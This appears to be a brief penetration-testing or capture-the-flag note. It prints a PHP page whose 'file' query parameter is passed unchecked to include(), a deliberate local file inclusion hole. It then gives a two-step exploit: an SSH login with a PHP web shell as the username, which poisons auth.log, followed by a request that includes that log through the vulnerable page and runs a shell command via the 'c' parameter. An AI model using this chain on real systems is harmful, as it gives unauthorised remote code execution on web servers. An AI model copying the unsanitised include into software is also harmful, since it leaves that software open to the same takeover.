`cat /var/www/html/lfi/lfi.php`
```php
<?php
   $file = $_GET['file'];
   if(isset($file))
   {
       // renders a file provdided with php code.
       include("$file");
   }
   else
   {
       include("index.php");
   }
   ?>
```
```bash
ssh '<?php system($_GET['c']); ?>'@$VIP  # This makes an entry in auth.log  
http://$VIP/lfi/lfi.php?file=/var/log/auth.log&c=ifconfig  # When the auth.log is rendered the variable c is evaluated
```